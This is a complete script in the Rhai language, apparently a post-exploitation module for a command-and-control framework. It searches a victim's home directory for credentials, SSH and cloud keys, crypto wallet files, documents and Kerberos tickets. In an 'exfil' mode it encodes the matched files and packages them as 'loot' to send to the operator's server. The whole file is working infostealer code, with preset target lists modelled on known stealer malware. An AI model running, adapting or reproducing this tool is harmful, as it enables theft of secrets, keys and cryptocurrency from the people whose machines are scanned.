// hunter.rhai - pattern-based file grabber with optional exfil (cross-platform).
//
// Usage:
// hunter -> %USERPROFILE% / $HOME, depth 4, report mode
// hunter <root> [depth] -> explicit root/depth, report mode
// hunter <root> <depth> report [preset] -> explicit report mode
// hunter <root> <depth> exfil [preset] [max_files] [max_size_kb]
//
// Modes:
// report (default) - text report of name/content hits only, nothing leaves
// the host in the output. Identical to historical hunter.
// exfil - matched files are collected (base64 + sha256) into a
// HUNTER_DUMP payload that the server stores in the
// session loot package. Exfil NEVER happens unless this
// mode is passed explicitly.
//
// Presets (pattern lists):
// all - classic secret name/content hints (default, historical behavior)
// crypto - desktop wallet files and wallet-app artifacts
// keys - private key material (.pem/.ppk/.key/.pfx/id_*/kdbx/keytab...)
// docs - document sweep (.txt/.doc/.docx/.pdf/.xls/.xlsx/.json/.kdbx/.rdp/.ppk/.pem)
// tickets - Kerberos ticket caches (.kirbi/.ccache/krb5cc)
//
// Exfil caps (defense against runaway transfers):
// max_files - default 25
// max_size_kb - default 256 KiB per file
// total budget - 12 MB of base64 payload per run (engine string limit guard)
//
// Content is only read for files <= 1 MiB. Directory walk caps at 5000 dirs.

// ── Args ────────────────────────────────────────────────────────────────────

let root = if args.len() > 0 { args[0] } else {
    if internal_env("OS") == "Windows_NT" { internal_env("USERPROFILE") } else { internal_env("HOME") }
};
if root.len() < 3 { return "hunter: could not determine a root directory"; }
let max_depth = if args.len() > 1 { parse_int(args[1]) } else { 4 };
let mode      = if args.len() > 2 { args[2].to_lower() } else { "report" };
let preset    = if args.len() > 3 { args[3].to_lower() } else { "all" };
let max_files = if args.len() > 4 { parse_int(args[4]) } else { 25 };
let max_size  = if args.len() > 5 { parse_int(args[5]) * 1024 } else { 256 * 1024 };
let scan_size = 1024 * 1024;          // content-scan ceiling (unchanged)
let exfil_budget = 12 * 1024 * 1024;  // base64 chars per run

if mode != "report" && mode != "exfil" {
    return "hunter: unknown mode '" + mode + "' (expected report|exfil)";
}
if preset != "all" && preset != "crypto" && preset != "keys" && preset != "docs" && preset != "tickets" {
    return "hunter: unknown preset '" + preset + "' (expected all|crypto|keys|docs|tickets)";
}

// ── Preset pattern lists ────────────────────────────────────────────────────
// name_hints: case-insensitive substring match on the file name.
// ext_hints: case-insensitive extension match (".pem" style).
// content_hints: case-insensitive substring match on file content.

let name_hints = [];
let ext_hints = [];
let content_hints = [];

if preset == "all" {
    name_hints = [".env", "credential", "password", "passwd", "secret", "token",
                  "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", ".aws", ".ssh",
                  "keytab", "kubeconfig", "npmrc", "dockercfg", "netrc", "history"];
    content_hints = ["password=", "passwd=", "secret", "token=", "api_key", "apikey",
                     "authorization: bearer", "begin rsa private key",
                     "begin openssh private key", "begin dsa private key",
                     "aws_access_key_id", "aws_secret_access_key", "client_secret"];
} else if preset == "crypto" {
    // Desktop wallets + wallet-app artifacts (aokigahara CollectWallets set).
    name_hints = ["wallet.dat", ".wallet", "electrum", "exodus", "wasabi",
                  "monero", "ledger", "trezor", "coinomi", "coinbase", "binance",
                  "metamask", "phantom", "keystore", "utc--", "atomic"];
    ext_hints = [".wallet", ".dat.wallet"];
} else if preset == "keys" {
    name_hints = ["id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "keytab",
                  "kubeconfig", "netrc", "npmrc", "dockercfg", "keystore",
                  "known_hosts", "authorized_keys"];
    ext_hints = [".pem", ".ppk", ".key", ".pfx", ".p12", ".asc", ".kdbx", ".keytab"];
    content_hints = ["begin rsa private key", "begin openssh private key",
                     "begin dsa private key", "begin ec private key",
                     "begin pgp private key", "begin encrypted private key"];
} else if preset == "docs" {
    // aokigahara CollectFiles Documents sweep - extension driven.
    ext_hints = [".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx",
                 ".json", ".kdbx", ".rdp", ".ppk", ".pem"];
} else if preset == "tickets" {
    // Kerberos ticket material (mimikatz/kekeo exports, ccache files).
    name_hints = ["kirbi", "ticket", "ccache", "krb5cc"];
    ext_hints = [".kirbi", ".ccache"];
}

// ── Small helpers ───────────────────────────────────────────────────────────

// Minimal JSON string escaping for paths embedded in the dump payload.
fn json_escape(s) {
    let out = "";
    for c in s {
        if c == '\\' { out += "\\\\"; }
        else if c == '"' { out += "\\\""; }
        else if c == '\n' { out += "\\n"; }
        else if c == '\r' { out += "\\r"; }
        else if c == '\t' { out += "\\t"; }
        else { out += c; }
    }
    out
}

// ── Walk ────────────────────────────────────────────────────────────────────

let hits = 0;
let sep = if internal_env("OS") == "Windows_NT" { "\\" } else { "/" };

// Report-mode output (historical format).
let report = "=== HUNTER " + root + " (depth " + max_depth + ", preset " + preset + ", mode " + mode + ") ===\n";

// Exfil-mode state.
let dump_files = "";        // JSON array body fragments
let dumped = 0;             // files collected so far
let skipped_cap = 0;        // matches dropped due to caps
let budget_used = 0;        // base64 chars emitted

// Iterative DFS with explicit stack of (path, depth).
let stack = [[root, 0]];
let visited = 0;

while stack.len() > 0 {
    let item = stack.pop();
    let dir = item[0];
    let depth = item[1];
    visited += 1;
    if visited > 5000 { report += "(walk cap reached at 5000 dirs)\n"; break; }

    let listing = internal_ls(dir);
    if internal_json_get(listing, "error") != "null" { continue; }

    let i = 0;
    loop {
        let name = internal_json_get(listing, i.to_string() + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i.to_string() + ".size"));
        i += 1;

        let full = dir + sep + name;

        if is_dir {
            if depth < max_depth {
                // skip noisy pseudo dirs on both platforms
                let ln = name.to_lower();
                if ln != "appdata" && ln != "node_modules" && ln != ".git" && ln != "__pycache__" && ln != ".cache" {
                    stack.push([full, depth + 1]);
                }
            }
            continue;
        }

        let lower_name = name.to_lower();
        let name_hit = false;
        for h in name_hints {
            if lower_name.contains(h) { name_hit = true; break; }
        }
        if !name_hit {
            for e in ext_hints {
                if lower_name.ends_with(e) { name_hit = true; break; }
            }
        }

        // Content scan only for reasonably-sized text files.
        let c_hit = false;
        let snippet = "";
        if content_hints.len() > 0 && size > 0 && size <= scan_size {
            let content = internal_read(full);
            if content.len() > 0 && !content.starts_with("Error") {
                let lower = content.to_lower();
                for h in content_hints {
                    if lower.contains(h) { c_hit = true; break; }
                }
                if c_hit {
                    // show the matching lines only, capped
                    let lines = content.split("\n");
                    let shown = 0;
                    for line in lines {
                        let ll = line.to_lower();
                        for h in content_hints {
                            if ll.contains(h) && shown < 5 {
                                snippet += "    | " + line.sub_string(0, if line.len() > 120 { 120 } else { line.len() }) + "\n";
                                shown += 1;
                                break;
                            }
                        }
                        if shown >= 5 { break; }
                    }
                }
            }
        }

        if name_hit || c_hit {
            hits += 1;
            if name_hit { report += "[name ] " + full + " (" + size + " bytes)\n"; }
            if c_hit    { report += "[cont ] " + full + "\n" + snippet; }

            // Exfil collection - only in exfil mode, only within caps.
            if mode == "exfil" {
                if dumped >= max_files || size > max_size || budget_used >= exfil_budget {
                    skipped_cap += 1;
                } else {
                    let hex = internal_read_bytes(full);
                    if hex.starts_with("Error") || hex.len() == 0 {
                        skipped_cap += 1;
                    } else {
                        let b64 = internal_base64_encode_hex(hex);
                        if budget_used + b64.len() > exfil_budget {
                            skipped_cap += 1;
                        } else {
                            let sha = internal_sha256_bytes(hex);
                            if dump_files.len() > 0 { dump_files += ","; }
                            dump_files += "{\"path\":\"" + json_escape(full) + "\""
                                + ",\"size\":" + size
                                + ",\"sha256\":\"" + sha + "\""
                                + ",\"b64\":\"" + b64 + "\"}";
                            dumped += 1;
                            budget_used += b64.len();
                        }
                    }
                }
            }
        }
    }
}

// ── Output ──────────────────────────────────────────────────────────────────

if mode == "exfil" {
    // HUNTER_DUMP is consumed server-side (mirrors SCREENSHOT_DUMP): matched
    // files are written into the session loot package; the operator sees a
    // one-line summary instead of the raw payload.
    let dump = "{\"root\":\"" + json_escape(root) + "\""
        + ",\"preset\":\"" + preset + "\""
        + ",\"matched\":" + hits
        + ",\"collected\":" + dumped
        + ",\"skipped_caps\":" + skipped_cap
        + ",\"files\":[" + dump_files + "]}";
    return "HUNTER_DUMP:" + dump;
}

report += "=== done: " + hits + " hit(s) across " + visited + " dir(s) ===\n";
report += "(report mode - re-run with mode 'exfil' to collect matched files into server loot)";
return report;
